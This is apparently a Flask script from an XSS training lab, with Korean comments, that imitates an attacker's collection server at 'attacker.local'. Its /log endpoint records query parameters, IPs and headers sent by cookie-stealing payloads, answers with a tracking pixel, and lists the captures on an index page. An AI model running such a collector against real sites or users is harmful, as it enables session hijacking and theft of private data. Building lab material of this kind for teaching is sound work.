import base64
from datetime import datetime
from zoneinfo import ZoneInfo

from flask import Flask, Response, jsonify, render_template, request


app = Flask(__name__)

# 공격자가 운영하는 수신 서버를 흉내 냅니다. 들어온 요청을 메모리에 쌓아 두고
# 화면에서 열람할 수 있게 합니다. (attacker.local)
captured = []
MAX_LOG = 200

# onerror 가 fetch 대신 이미지 로딩을 쓰더라도 깨지지 않도록 1x1 투명 GIF 를 돌려줍니다.
PIXEL = base64.b64decode(
    "R0lGODlhAQABAIAAAAAAAP///ywAAAAAAQABAAACAUwAOw=="
)


def _record():
    now = datetime.now(ZoneInfo("Asia/Seoul"))
    captured.append(
        {
            "time": now.strftime("%Y-%m-%d %H:%M:%S"),
            "ip": request.headers.get("X-Forwarded-For", request.remote_addr or "-"),
            "method": request.method,
            "path": request.full_path.rstrip("?"),
            "query": {key: request.args.get(key) for key in request.args},
            "user_agent": request.headers.get("User-Agent", "-"),
            "referer": request.headers.get("Referer", "-"),
        }
    )
    del captured[:-MAX_LOG]


@app.get("/health")
def health():
    return jsonify(status="ok")


@app.route("/log", methods=["GET", "POST"])
def log():
    """공격 페이로드가 쿠키를 실어 보내는 수신 지점입니다."""
    _record()
    return Response(PIXEL, mimetype="image/gif")


@app.get("/")
def index():
    return render_template("index.html", captured=list(reversed(captured)))


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=80)
